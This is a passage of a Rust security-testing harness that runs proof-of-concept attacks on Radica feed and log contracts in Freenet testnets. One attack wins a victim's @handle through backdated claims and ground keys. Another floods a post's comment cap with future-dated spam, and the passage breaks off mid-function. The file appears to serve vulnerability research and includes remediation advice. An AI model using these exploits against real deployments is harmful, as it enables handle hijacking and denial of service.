//! Radica attack implementations against the real deployed feed/log/media WASM on real nodes.
//!
//! Confirmed vectors (see research/radica/FINDINGS.md, research/radica/evidence/*.json):
//! * FDA-R-01 `radica.handle-backdate` — the @handle oracle bootstrap / in-window backdate /
//!   tie-grind / stale-tie cases; faithful Rust port of shared/handles.js cross-checked with
//!   the real JS via Node when available, and the winning claims+attestations accepted on-node.
//! * FDA-R-02 `radica.feed-future-divergence` — a future-dated first PUT stores non-owner
//!   future comments that Update drops; 500 future comments lock the post cap.
//! * FDA-R-03 `radica.log-shared-fill` — 10,000 free legacy entries fill an ownerless shared log;
//!   later claims/attestations fail with "log is full".
//! * FDA-R-04/05 `radica.feed-legacy-pow-bypass` — v=None comments/likes skip 12-bit PoW.
//! * FDA-R-05B `radica.feed-legacy-comment-replay` — legacy comment has no feed owner in its
//!   signature; cross-feed replay accepted while the v3 control is rejected.
//! * FDA-R-06 `radica.log-dm-acl` — DM logs accept entries from non-participants; owner is None
//!   so participants need PoW and future-dated entries are dropped.
//! * control `control.feed-legacy-profile` — profile enc_pub is signed; historical profile/v2
//!   records are rejected.

use crate::attacks::*;
use crate::freenet::contracts::unique_suffix;
use crate::freenet::radica as rc;
use crate::freenet::ws::{blake3_hex, BIG_TIMEOUT};
use crate::keys;
use crate::model::*;
use crate::state::AppState;
use anyhow::{anyhow, Result};
use serde_json::{json, Value};
use std::collections::BTreeMap;
use std::sync::Arc;
use std::time::Duration;

pub(crate) const LOG_HANDLES_ARTIFACT: &str = "preset-radica-log-handles";
const FEED_ARTIFACT: &str = "preset-radica-feed";
const ATTESTER_LABEL: &str = "freenet-loophole:attester-test:v1";
const HANDLE: &str = "loopholehandle";
/// A fixed past ms timestamp (2023-11) so update_state never treats claims as future-dated.
const T: u64 = 1_700_000_000_000;

pub(crate) fn pick_node(ctx: &AttackContext, inst: &InstanceCtx) -> usize {
    ctx.node_index.unwrap_or(0).min(inst.node_count.saturating_sub(1))
}

pub(crate) fn base_details(inst: &InstanceCtx, extra: Value) -> Value {
    let mut m = json!({
        "artifact_id": inst.artifact_id,
        "instance_id": inst.db_id,
        "freenet_instance_id": inst.freenet_id,
        "testnet_id": inst.testnet_id,
        "artifact_kind": inst.kind,
        "params_hex": inst.params_hex,
        "node_count": inst.node_count,
    });
    if let (Some(a), Some(b)) = (m.as_object_mut(), extra.as_object()) {
        for (k, v) in b {
            a.insert(k.clone(), v.clone());
        }
    }
    m
}

pub(crate) async fn get_state_at(inst: &InstanceCtx, node: usize) -> Result<Vec<u8>> {
    let mut last = String::new();
    for attempt in 0..3 {
        let r = fetch_state(inst.ws(node)?, &inst.freenet_id, BIG_TIMEOUT).await?;
        if let Some(s) = r.state {
            return Ok(s);
        }
        last = r.error_text();
        if attempt < 2 {
            tokio::time::sleep(Duration::from_millis(500)).await;
        }
    }
    Err(anyhow!("GET {} on node {node} failed: {last}", inst.freenet_id))
}

pub(crate) async fn fresh_log(
    state: &Arc<AppState>,
    testnet_id: &str,
    name: &str,
    params: &[u8],
    initial_state: Option<Vec<u8>>,
) -> Result<InstanceCtx> {
    let inst = crate::freenet::import_instance(
        state,
        testnet_id,
        ImportContractRequest {
            artifact_id: LOG_HANDLES_ARTIFACT.to_string(),
            name: Some(name.to_string()),
            params_hex: Some(hex::encode(params)),
            state_hex: initial_state.map(hex::encode),
            all_nodes: true,
        },
    )
    .await?;
    load_instance_ctx(state, &inst.id).await
}

fn require_owner(inst: &InstanceCtx, owner_label: &str) -> Result<()> {
    let expected = keys::pubkey_bytes(owner_label);
    if inst.params.len() < 32 || inst.params[..32] != expected {
        return Err(anyhow!(
            "feed instance {} is owned by a different key than {}; omit instance_id to create a fresh lab feed",
            inst.freenet_id,
            owner_label
        ));
    }
    Ok(())
}

async fn existing_or_fresh_feed(
    state: &Arc<AppState>,
    env: &AttackEnv,
    ctx: &AttackContext,
    owner_label: &str,
    unique_prefix: &str,
    name: &str,
) -> Result<(InstanceCtx, bool)> {
    if !ctx.instance_id.is_empty() {
        let c = load_instance_ctx(state, &ctx.instance_id).await?;
        if c.kind != "radica_feed" {
            return Err(anyhow!(
                "instance {} is kind '{}', expected radica_feed",
                ctx.instance_id,
                c.kind
            ));
        }
        require_owner(&c, owner_label)?;
        return Ok((c, false));
    }
    let params = rc::feed_params(owner_label, &unique_suffix(unique_prefix));
    let c = fresh_instance(
        state,
        &env.testnet_id,
        FEED_ARTIFACT,
        name,
        hex::encode(&params),
        None,
    )
    .await?;
    Ok((c, true))
}

// ===========================================================================
// FDA-R-01  radica.handle-backdate
// ===========================================================================

struct OracleCase {
    name: &'static str,
    entries: Vec<rc::LogEntry>,
    state: rc::OracleState,
    now: u64,
    expect: &'static str, // attacker | attackerLow | victim
}

fn node_oracle_crosscheck(input: &Value) -> Value {
    let js_path = std::env::var("LOOPHOLE_HANDLES_JS")
        .unwrap_or_else(|_| "/home/maciej/radica/shared/handles.js".to_string());
    if !std::path::Path::new(&js_path).exists() {
        return json!({"available": false, "matches": Value::Null, "note": format!("{js_path} not present; using the Rust port only")});
    }
    let node_ok = std::process::Command::new("node")
        .arg("--version")
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false);
    if !node_ok {
        return json!({"available": false, "matches": Value::Null, "note": "node binary not available; using the Rust port only"});
    }
    let script = format!(
        r#"
import {{ planHandleAttestations, foldHandles }} from 'file://{js_path}';
const input = JSON.parse(process.env.LOOPHOLE_ORACLE_INPUT);
const out = input.cases.map(c => {{
  const plan = planHandleAttestations({{ entries: c.entries, attesterPk: input.attesterPk, issuers: input.issuers, state: c.state, now: c.now }});
  const tier2 = foldHandles(c.entries, []);
  const after = foldHandles([...c.entries, ...c.published], c.foldIssuers);
  const mapObj = m => Object.fromEntries([...m.entries()].sort());
  return {{
    name: c.name,
    plan: {{ toPublish: plan.toPublish, nextState: plan.nextState }},
    tier2: {{ byHandle: mapObj(tier2.byHandle), attested: [...tier2.attested].sort() }},
    after: {{ byHandle: mapObj(after.byHandle), attested: [...after.attested].sort() }},
  }};
}});
console.log(JSON.stringify({{ cases: out }}));
"#,
        js_path = js_path
    );
    let payload = input.to_string();
    match std::process::Command::new("node")
        .arg("--input-type=module")
        .arg("-e")
        .arg(&script)
        .env("LOOPHOLE_ORACLE_INPUT", &payload)
        .output()
    {
        Ok(o) if o.status.success() => {
            let stdout = String::from_utf8_lossy(&o.stdout).to_string();
            match serde_json::from_str::<Value>(stdout.trim()) {
                Ok(v) => json!({"available": true, "matches": Value::Null, "output": v}),
                Err(e) => json!({"available": false, "matches": Value::Null, "note": format!("node output parse error: {e}"), "stdout": stdout.chars().take(500).collect::<String>()}),
            }
        }
        Ok(o) => json!({"available": false, "matches": Value::Null, "note": "node script failed", "stderr": String::from_utf8_lossy(&o.stderr).chars().take(800).collect::<String>()}),
        Err(e) => json!({"available": false, "matches": Value::Null, "note": format!("spawn node failed: {e}")}),
    }
}

fn compare_oracle_with_node(rust_cases: &[Value], node_output: &Value) -> bool {
    let Some(node_cases) = node_output.get("cases").and_then(Value::as_array) else {
        return false;
    };
    if node_cases.len() != rust_cases.len() {
        return false;
    }
    for (rcase, ncase) in rust_cases.iter().zip(node_cases.iter()) {
        if rcase["name"] != ncase["name"] {
            return false;
        }
        // Planner toPublish comparison (owner, handle, claim_ts, claim_sig, observed_at).
        let rp = rcase["planner"]["to_publish"].as_array().cloned().unwrap_or_default();
        let np = ncase["plan"]["toPublish"].as_array().cloned().unwrap_or_default();
        if rp.len() != np.len() {
            return false;
        }
        for (a, b) in rp.iter().zip(np.iter()) {
            for key in ["owner", "handle", "claim_ts", "claim_sig", "observed_at"] {
                if a.get(key) != b.get(key) {
                    return false;
                }
            }
        }
        // fold after oracle: byHandle map.
        let r_after = &rcase["fold_after_oracle"]["byHandle"];
        let n_after = &ncase["after"]["byHandle"];
        if r_after != n_after {
            return false;
        }
        // tier2 byHandle.
        if &rcase["tier2_before_attestation"] != &ncase["tier2"]["byHandle"] {
            return false;
        }
        // nextState firstSeen (same keys and values).
        let rf = rcase["planner"]["next_state"]["firstSeen"].as_object().cloned().unwrap_or_default();
        let nf = ncase["plan"]["nextState"]["firstSeen"].as_object().cloned().unwrap_or_default();
        if rf.len() != nf.len() || rf.iter().any(|(k, v)| nf.get(k) != Some(v)) {
            return false;
        }
    }
    true
}

/// Compare just the fold winners against the expected keys in `case_views`. The full strict
/// comparison can differ on incidental planner fields while the security outcome (who wins) is
/// identical; keeping both lets us report the difference honestly without losing the verdict.
fn node_winners_match(rust_cases: &[Value], node_output: &Value) -> Option<bool> {
    let node_cases = node_output.get("cases").and_then(Value::as_array)?;
    if node_cases.len() != rust_cases.len() {
        return Some(false);
    }
    for (rcase, ncase) in rust_cases.iter().zip(node_cases.iter()) {
        let expected = rcase["expected_pubkey"].as_str()?;
        let actual = ncase["after"]["byHandle"].get(HANDLE).and_then(Value::as_str);
        if actual != Some(expected) {
            return Some(false);
        }
    }
    Some(true)
}

pub async fn attack_handle_backdate(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let unique = unique_suffix("hb");
    let params = rc::handles_log_params(&unique);
    let params_hex = hex::encode(&params);
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let attester_pk = keys::pubkey_hex(ATTESTER_LABEL);
    let victim_pk = keys::pubkey_hex(keys::VICTIM_LABEL);
    let attacker_pk = keys::pubkey_hex(keys::ATTACKER_LABEL);
    let issuers_prod: Vec<String> = rc::PROD_HANDLE_ISSUERS.iter().map(|s| s.to_string()).collect();

    let victim_id = rc::claim_id("loopholevic");
    let attacker_id = rc::claim_id("loopholeatk");
    let victim_claim = rc::handle_claim_entry(keys::VICTIM_LABEL, &params_hex, &victim_id, HANDLE, T);
    let attacker_claim_ts1 = rc::handle_claim_entry(keys::ATTACKER_LABEL, &params_hex, &attacker_id, HANDLE, 1);
    let attacker_claim_back = rc::handle_claim_entry(keys::ATTACKER_LABEL, &params_hex, &attacker_id, HANDLE, T - 1);
    let _attacker_claim_eq = rc::handle_claim_entry(keys::ATTACKER_LABEL, &params_hex, &attacker_id, HANDLE, T);
    // Grind a key whose pubkey hex sorts before the victim's (attacker-controlled tie-break).
    let (grind_label, grind_pk, _) = rc::grind_key_before(&victim_pk, &attacker_id);
    let grind_claim_eq = rc::handle_claim_entry(&grind_label, &params_hex, &attacker_id, HANDLE, T);
    let grind_claim_ts1 = rc::handle_claim_entry(&grind_label, &params_hex, &attacker_id, HANDLE, 1);

    let cases = vec![
        OracleCase {
            name: "A_bootstrap_ts1",
            entries: vec![attacker_claim_ts1.clone(), victim_claim.clone()],
            state: rc::OracleState { bootstrapped: false, first_seen: BTreeMap::new() },
            now: T + 5_000,
            expect: "attacker",
        },
        OracleCase {
            name: "B_post_bootstrap_ts_victim_minus_1",
            entries: vec![attacker_claim_back.clone(), victim_claim.clone()],
            state: rc::OracleState { bootstrapped: true, first_seen: BTreeMap::new() },
            now: T + 5_000,
            expect: "attacker",
        },
        OracleCase {
            name: "C_post_bootstrap_equal_ts_low_key",
            entries: vec![grind_claim_eq.clone(), victim_claim.clone()],
            state: rc::OracleState { bootstrapped: true, first_seen: BTreeMap::new() },
            now: T + 5_000,
            expect: "attackerLow",
        },
        OracleCase {
            name: "D_control_post_bootstrap_ts1_mitigated",
            entries: vec![attacker_claim_ts1.clone(), victim_claim.clone()],
            state: rc::OracleState { bootstrapped: true, first_seen: BTreeMap::new() },
            now: T + 5_000,
            expect: "victim",
        },
        OracleCase {
            name: "E_post_bootstrap_stale_claims_tie",
            entries: vec![grind_claim_ts1.clone(), victim_claim.clone()],
            state: rc::OracleState { bootstrapped: true, first_seen: BTreeMap::new() },
            now: T + rc::MAX_LOG_SKEW_MS + 60_000,
            expect: "attackerLow",
        },
    ];

    let mut case_views: Vec<Value> = Vec::new();
    let mut all_pass = true;
    let mut case_a_published: Vec<rc::LogEntry> = Vec::new();
    let mut case_a_claims: Vec<rc::LogEntry> = Vec::new();
    let mut node_crosscheck_input_cases: Vec<Value> = Vec::new();
    for (ci, case) in cases.iter().enumerate() {
        let plan = rc::plan_handle_attestations(&case.entries, &attester_pk, &issuers_prod, &case.state, case.now);
        let published: Vec<rc::LogEntry> = plan
            .to_publish
            .iter()
            .map(|att| rc::attestation_entry(ATTESTER_LABEL, &params_hex, att, case.now + 1))
            .collect();
        let mut all_entries = case.entries.clone();
        all_entries.extend(published.iter().cloned());
        let fold_after = rc::fold_handles(&all_entries, &[attester_pk.clone()]);
        let tier2 = rc::fold_handles(&case.entries, &[]);
        let winner_after = fold_after.by_handle.get(HANDLE).cloned();
        let expected_pk = match case.expect {
            "attacker" => attacker_pk.clone(),
            "attackerLow" => grind_pk.clone(),
            _ => victim_pk.clone(),
        };
        let pass = winner_after.as_deref() == Some(expected_pk.as_str());
        all_pass &= pass;
        let entry_view = |e: &rc::LogEntry| {
            json!({"author": e.author, "id": e.id, "ts": e.ts, "v": e.v, "nonce": e.nonce, "body": e.body, "sig_prefix": e.sig.chars().take(16).collect::<String>()})
        };
        let mut entries_json: Vec<Value> = case.entries.iter().map(entry_view).collect();
        entries_json.sort_by(|a, b| a["author"].as_str().cmp(&b["author"].as_str()));
        let published_json: Vec<Value> = published.iter().map(entry_view).collect();
        case_views.push(json!({
            "name": case.name,
            "now": case.now,
            "state_before": case.state.to_json(),
            "entries": entries_json,
            "planner": {
                "to_publish": plan.to_publish,
                "next_state": plan.next_state.to_json(),
            },
            "published_attestations": published_json,
            "fold_after_oracle": {
                "byHandle": fold_after.by_handle,
                "byPubkey": fold_after.by_pubkey,
                "attested": fold_after.attested,
            },
            "tier2_before_attestation": tier2.by_handle,
            "expected": case.expect,
            "expected_pubkey": expected_pk,
            "winner_after_oracle": winner_after,
            "tier2_winner": tier2.by_handle.get(HANDLE),
            "pass": pass,
        }));
        observations.push(format!(
            "case {}: bootstrapped={} now={} -> winner_after_oracle={:?} (expected {}), planner attests {:?}, tier2_winner={:?}, pass={pass}",
            case.name,
            case.state.bootstrapped,
            case.now,
            winner_after,
            case.expect,
            plan.to_publish.iter().map(|a| (a.owner.clone(), a.handle.clone(), a.observed_at)).collect::<Vec<_>>(),
            tier2.by_handle.get(HANDLE),
        ));
        let entry_full = |e: &rc::LogEntry| {
            json!({"author": e.author, "id": e.id, "ts": e.ts, "v": e.v, "nonce": e.nonce, "body": e.body, "sig": e.sig})
        };
        node_crosscheck_input_cases.push(json!({
            "name": case.name,
            "entries": case.entries.iter().map(entry_full).collect::<Vec<_>>(),
            "state": case.state.to_json(),
            "now": case.now,
            "published": published.iter().map(entry_full).collect::<Vec<_>>(),
            "foldIssuers": [attester_pk.clone()],
        }));
        if ci == 0 {
            case_a_claims = case.entries.clone();
            case_a_published = published;
        }
    }
    steps.push(
        "Built signed v2 handle_claim entries with 12-bit PoW for attacker and victim claims (attacker ts=1, victim ts=T; in-window backdate ts=T-1; equal-ts and stale-tie with a ground attacker key sorting before the victim) and ran the Rust port of planHandleAttestations/foldHandles.".to_string(),
    );

    // Cross-check the Rust port against the real shared/handles.js via Node if available.
    let crosscheck_input = json!({
        "attesterPk": attester_pk,
        "issuers": issuers_prod,
        "cases": node_crosscheck_input_cases,
    });
    let mut crosscheck = node_oracle_crosscheck(&crosscheck_input);
    let (node_matches, node_winners) = if crosscheck["available"].as_bool() == Some(true) {
        let m = compare_oracle_with_node(&case_views, &crosscheck["output"]);
        let w = node_winners_match(&case_views, &crosscheck["output"]);
        crosscheck["matches"] = json!(m);
        crosscheck["winners_match"] = json!(w);
        (Some(m), w)
    } else {
        (None, None)
    };
    observations.push(format!(
        "oracle cross-check vs real shared/handles.js: available={}, strict_match={:?}, winners_match={:?}, note={:?}",
        crosscheck["available"], node_matches, node_winners, crosscheck["note"]
    ));

    // ---- On-node proof: first-PUT the winning claims (case A) and publish the attestation ----
    let claims_state = rc::log_state_from(case_a_claims.clone());
    let claims_bytes = claims_state.to_bytes()?;
    let log_inst = fresh_log(
        state,
        &env.testnet_id,
        "handles oracle probe",
        &params,
        Some(claims_bytes.clone()),
    )
    .await?;
    let node = pick_node(ctx, &log_inst);
    let ws0 = log_inst.ws(node)?.to_string();
    let after_put = get_state_at(&log_inst, node).await?;
    let stored_claims = rc::LogState::from_bytes(&after_put)?;
    let claims_count = stored_claims.entries.len();
    let attacker_claim_present = stored_claims.entry_by_id(&attacker_id).is_some();
    let victim_claim_present = stored_claims.entry_by_id(&victim_id).is_some();
    observations.push(format!(
        "on-node first PUT of claims state: accepted, entries={claims_count} (attacker ts=1 present={attacker_claim_present}, victim ts=T present={victim_claim_present}), state {} bytes hash {}",
        after_put.len(),
        blake3_hex(&after_put)
    ));

    let att_state = rc::log_state_from(case_a_published.clone());
    let att_bytes = att_state.to_bytes()?;
    let att_req = request_payload(
        "UpdateData::Delta",
        node,
        &ws0,
        &log_inst.freenet_id,
        &params_hex,
        Some(&att_bytes),
        json!({"entries": case_a_published.len(), "reason": "publish oracle handle_attest for case A winner"}),
    );
    let att_reply = send_update(&log_inst, node, "delta", &att_bytes, BIG_TIMEOUT).await?;
    let after_att = get_state_at(&log_inst, node).await?;
    let stored_after = rc::LogState::from_bytes(&after_att)?;
    let att_entry = stored_after.entries.values().find(|e| e.body.contains("\"type\":\"handle_attest\""));
    let att_body: Value = att_entry
        .and_then(|e| serde_json::from_str(&e.body).ok())
        .unwrap_or(Value::Null);
    let attestation_published = att_reply.is_update_ok()
        && att_entry.is_some()
        && att_body["owner"].as_str() == Some(attacker_pk.as_str())
        && att_body["handle"].as_str() == Some(HANDLE)
        && att_body["observed_at"].as_u64() == Some(1);
    steps.push(format!(
        "Published the planner's case-A handle_attest (observed_at=1, owner=attacker) to the log via UpdateData::Delta: update_ok={}, stored attestation claims owner={:?}, handle={:?}, observed_at={:?}; log state now {} entries ({} bytes).",
        att_reply.is_update_ok(),
        att_body["owner"],
        att_body["handle"],
        att_body["observed_at"],
        stored_after.entries.len(),
        after_att.len()
    ));
    observations.push(format!(
        "on-node attestation publish: update_ok={}, attestation_published={attestation_published}, entries={}, state hash {}",
        att_reply.is_update_ok(),
        stored_after.entries.len(),
        blake3_hex(&after_att)
    ));

    evidence.push(json_draft(
        EvidenceKind::Note,
        "handles oracle cases (Rust port of shared/handles.js)",
        &json!({
            "handle": HANDLE,
            "keys": {"victim": victim_pk, "attacker": attacker_pk, "attackerLow": grind_pk, "attackerLowBeforeVictim": grind_pk < victim_pk, "attester": attester_pk, "production_issuers": issuers_prod},
            "constants": {"T": T, "MAX_SKEW_MS": rc::MAX_LOG_SKEW_MS, "POW_BITS": rc::POW_BITS},
            "cases": case_views,
            "node_crosscheck": crosscheck,
            "all_cases_pass": all_pass,
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Request,
        "on-node handle claims first PUT and attestation update",
        &json!({
            "first_put": {"action": "Put (fresh log)", "node": node, "ws_url": ws0, "freenet_instance_id": log_inst.freenet_id, "params_hex": params_hex, "state_len": claims_bytes.len(), "state_hash": blake3_hex(&claims_bytes)},
            "attestation_update": att_req,
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "on-node handle claims/attestation responses",
        &json!({
            "attestation_update": response_payload(&att_reply),
            "claims_state_entries": stored_claims.entries.len(),
            "after_attestation_entries": stored_after.entries.len(),
            "attestation_body": att_body,
            "attestation_published": attestation_published,
        }),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "handles log state after claims first PUT",
        after_put.clone(),
        json!({"entries": claims_count, "state_hash": blake3_hex(&after_put), "node": node}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "handles log state after publishing oracle attestation",
        after_att.clone(),
        json!({"entries": stored_after.entries.len(), "state_hash": blake3_hex(&after_att), "node": node}),
    ));

    let node_proof_ok = claims_count >= 2 && claims_bytes == after_put && att_reply.is_update_ok() && attestation_published;
    // The verdict rests on the winners matching (and on the on-node acceptance). A strict
    // field-level mismatch in the JS cross-check is reported in details but does not overturn a
    // winner-level match; a winner-level mismatch does.
    let proven = all_pass && node_proof_ok && node_winners != Some(false);
    if proven {
        facts.push(format!(
            "FDA-R-01: the @handle oracle loses to attacker-chosen claim timestamps in 4 cases — (A) bootstrap ts=1 attested at observed_at=1, (B) post-bootstrap in-window ts=victim_ts-1, (C) equal-ts tie won by a ground attacker key ({grind_pk} < victim {victim_pk}), (E) stale-claim tie after clamp won by the ground key; only (D) plain post-bootstrap ts=1 was mitigated (victim won). Tier-2 offline fold picks the ts=1 attacker in all cases."
        ));
        facts.push(format!(
            "FDA-R-01: log.wasm accepted the claims state first PUT ({claims_count} entries) and the published handle_attest (owner=attacker, handle={HANDLE}, observed_at=1) on node {node}; instance {}.",
            log_inst.freenet_id
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "Rust port of shared/handles.js on real log.wasm-accepted claims: attacker wins A (bootstrap ts=1), B (in-window ts=victim-1), C (equal-ts tie by ground key) and E (stale tie after clamp); only D (plain post-bootstrap ts=1) is mitigated in favour of the victim. The real shared/handles.js cross-check {}; node accepted the claims first PUT and the oracle's handle_attest (observed_at=1) on the handles log.",
            if node_matches == Some(true) { "matches the Rust port exactly" } else if node_winners == Some(true) { "matched the Rust port on winner outcomes (incidental planner fields differed; see details)" } else if node_matches == Some(false) || node_winners == Some(false) { "DISAGREED with the Rust port" } else { "was unavailable at runtime (Rust port used; evidence JSON matches it)" }
        ),
        root_cause: "handle_claim.ts is attacker-chosen and only upper-bounded by MAX_SKEW_MS. The planner's firstSeen bootstrap uses min(claim.ts, now) and post-bootstrap effectiveTs uses the claim timestamp whenever it is inside seenAt +/- MAX_LOG_SKEW_MS; ties sort by owner+id, which an attacker can grind. foldHandles' unattested Tier-2 fallback orders purely by ts. The log contract has no past timestamp floor.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Never trust claimant-supplied timestamps for ownership: anchor first observation server-side, reject claims older than a window, break ties by a non-grindable deterministic value (e.g. handle-scoped hash of the signed claim independent of the key), and require attestation (not Tier-2 chronological fallback) before a handle is resolvable.".to_string(),
        target: format!("radica_log.wasm (handles) instance {}", log_inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &log_inst,
            json!({
                "node": node,
                "all_cases_pass": all_pass,
                "node_proof_ok": node_proof_ok,
                "node_crosscheck_matches_rust": node_matches,
                "cases": case_views.iter().map(|c| json!({"name": c["name"], "expected": c["expected"], "winner": c["winner_after_oracle"], "pass": c["pass"], "tier2_winner": c["tier2_winner"]})).collect::<Vec<_>>(),
                "node_proof": {
                    "claims_entries": claims_count,
                    "attacker_claim_present": attacker_claim_present,
                    "victim_claim_present": victim_claim_present,
                    "attestation_published": attestation_published,
                    "attestation_observed_at": att_body["observed_at"],
                    "attestation_owner": att_body["owner"],
                },
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(log_inst.db_id),
    })
}

// ===========================================================================
// FDA-R-02  radica.feed-future-divergence
// ===========================================================================

fn feed_compact(state: &rc::FeedState, legit_key: &str, now: u64) -> Value {
    let future_threshold = now + rc::MAX_LOG_SKEW_MS;
    let mut posts = Vec::new();
    for (id, p) in &state.posts {
        let cts: Vec<u64> = p.comments.values().map(|c| c.timestamp).collect();
        posts.push(json!({
            "id": id,
            "comment_count": p.comments.len(),
            "like_count": p.likes.len(),
            "min_comment_ts": cts.iter().min(),
            "max_comment_ts": cts.iter().max(),
            "future_comment_count": cts.iter().filter(|t| **t > future_threshold).count(),
            "legit_comment_present": p.comments.contains_key(legit_key),
            "comment_authors": p.comments.values().map(|c| c.author.clone()).collect::<std::collections::BTreeSet<_>>(),
            "first_comment_keys": p.comments.keys().take(3).cloned().collect::<Vec<_>>(),
        }));
    }
    json!({"owner": state.owner, "post_count": state.posts.len(), "posts": posts})
}

pub async fn attack_feed_future_divergence(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let unique = unique_suffix("fu");
    let params = rc::feed_params(keys::VICTIM_LABEL, &unique);
    let params_hex = hex::encode(&params);
    let owner_hex = rc::feed_owner_hex(keys::VICTIM_LABEL);
    let now = now_ms();
    let future_ts_base = now + 24 * 3600 * 1000 + 60_000;
    let future_count = param_u64(ctx, "future_comments", 500) as usize;
    let post_id = format!("loophole-future-post-{unique}");
    let legit_key = format!("{}:{}", keys::pubkey_hex(keys::PEER_A_LABEL), "legit-comment-1");

    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let post = rc::make_post(keys::VICTIM_LABEL, &post_id, "future comment target", now - 60_000, true);
    let mut baseline = rc::empty_feed(keys::VICTIM_LABEL);
    baseline.posts.insert(post_id.clone(), post.clone());
    let baseline_bytes = baseline.to_bytes()?;

    // A: future state = post + N future-dated non-owner legacy comments.
    let mut future_state = baseline.clone();
    let mut comments = BTreeMap::new();
    for i in 0..future_count {
        let id = format!("future-cmt-{i:03}");
        let c = rc::make_comment_legacy(
            keys::ATTACKER_LABEL,
            &id,
            &post_id,
            &format!("future spam {i}"),
            future_ts_base + i as u64,
        );
        comments.insert(format!("{}:{}", c.author, c.id), c);
    }
    future_state.posts.get_mut(&post_id).unwrap().comments = comments;
    let future_bytes = future_state.to_bytes()?;
    let future_comments_ident: Vec<Value> = future_state
        .posts
        .get(&post_id)
        .map(|p| {
            p.comments
                .values()
                .take(3)
                .map(|c| json!({"author": c.author, "id": c.id, "ts": c.timestamp, "v": c.v}))
                .collect()
        })
        .unwrap_or_default();
    steps.push(format!(
        "Built feed A state ({} B) containing the owner post and {future_count} non-owner legacy comments dated now+24h (ts={future_ts_base}..); validate_state is clock-free so first PUT accepts it.",
        future_bytes.len()
    ));

    // ---- Node B: main testnet. Seed baseline, then deliver the future state as Update(State). ----
    let main_inst = fresh_instance(
        state,
        &env.testnet_id,
        FEED_ARTIFACT,
        "future-divergence node B",
        params_hex.clone(),
        Some(hex::encode(&baseline_bytes)),
    )
    .await?;
    let node_b = pick_node(ctx, &main_inst);
    let ws_b = main_inst.ws(node_b)?.to_string();
    let b_base_bytes = get_state_at(&main_inst, node_b).await?;
    let b_base_state = rc::FeedState::from_bytes(&b_base_bytes)?;
    let b_base_desc = feed_compact(&b_base_state, &legit_key, now);
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "feed B baseline state (owner post, no comments)",
        b_base_bytes.clone(),
        json!({"description": b_base_desc, "node": node_b}),
    ));
    observations.push(format!(
        "node B baseline: post={post_id}, comments={}, state {} bytes hash {}",
        b_base_state.post(&post_id).map(|p| p.comments.len()).unwrap_or(0),
        b_base_bytes.len(),
        blake3_hex(&b_base_bytes)
    ));

    let b_future_req = request_payload(
        "UpdateData::State",
        node_b,
        &ws_b,
        &main_inst.freenet_id,
        &params_hex,
        Some(&future_bytes),
        json!({"future_comments": future_count, "reason": "deliver future-dated first-PUT state via Update on an existing feed"}),
    );
    let b_future_reply = send_update(&main_inst, node_b, "state", &future_bytes, BIG_TIMEOUT).await?;
    let b_after_future_bytes = get_state_at(&main_inst, node_b).await?;
    let b_after_future_state = rc::FeedState::from_bytes(&b_after_future_bytes)?;
    let b_after_future_desc = feed_compact(&b_after_future_state, &legit_key, now);
    let b_dropped = b_after_future_state
        .post(&post_id)
        .map(|p| p.comments.len())
        .unwrap_or(999)
        == 0
        && b_after_future_state == b_base_state;
    observations.push(format!(
        "node B Update(State) with future state: update_ok={}, comments after={}, future records dropped={b_dropped}, state hash {}",
        b_future_reply.is_update_ok(),
        b_after_future_state.post(&post_id).map(|p| p.comments.len()).unwrap_or(999),
        blake3_hex(&b_after_future_bytes)
    ));

    // ---- Node A: isolated single-node testnet, first-PUT the future state. ----
    let future_bytes_c = future_bytes.clone();
    let params_hex_c = params_hex.clone();
    let post_id_c = post_id.clone();
    let legit_key_c = legit_key.clone();
    let owner_hex_c = owner_hex.clone();
    let post_c = post.clone();
    let aux = with_aux_testnet(state, "loophole-future-divergence-aux", |aux| async move {
        let inst_a = fresh_instance(
            &state,
            &aux.id,
            FEED_ARTIFACT,
            "future-divergence node A",
            params_hex_c,
            Some(hex::encode(&future_bytes_c)),
        )
        .await?;
        let na = 0usize;
        let a_after_put_bytes = get_state_at(&inst_a, na).await?;
        let a_after_put = rc::FeedState::from_bytes(&a_after_put_bytes)?;
        let a_desc = feed_compact(&a_after_put, &legit_key_c, now);
        let a_count = a_after_put.post(&post_id_c).map(|p| p.comments.len()).unwrap_or(0);
        let a_future_count = a_after_put
            .post(&post_id_c)
            .map(|p| p.comments.values().filter(|c| c.timestamp > now + rc::MAX_LOG_SKEW_MS).count())
            .unwrap_or(0);

        // Legitimate non-owner comment dated now is accepted by merge but evicted by the cap.
        let legit = rc::make_comment_legacy(keys::PEER_A_LABEL, "legit-comment-1", &post_id_c, "I actually commented here", now);
        let mut delta = rc::FeedState {
            owner: owner_hex_c.clone(),
            ..Default::default()
        };
        let mut dpost = post_c.clone();
        dpost.comments.insert(format!("{}:{}", legit.author, legit.id), legit);
        delta.posts.insert(post_id_c.clone(), dpost);
        let delta_bytes = delta.to_bytes()?;
        let a_legit_reply = send_update(&inst_a, na, "delta", &delta_bytes, BIG_TIMEOUT).await?;
        let a_after_legit_bytes = get_state_at(&inst_a, na).await?;
        let a_after_legit = rc::FeedState::from_bytes(&a_after_legit_bytes)?;
        let a_after_legit_desc = feed_compact(&a_after_legit, &legit_key_c, now);
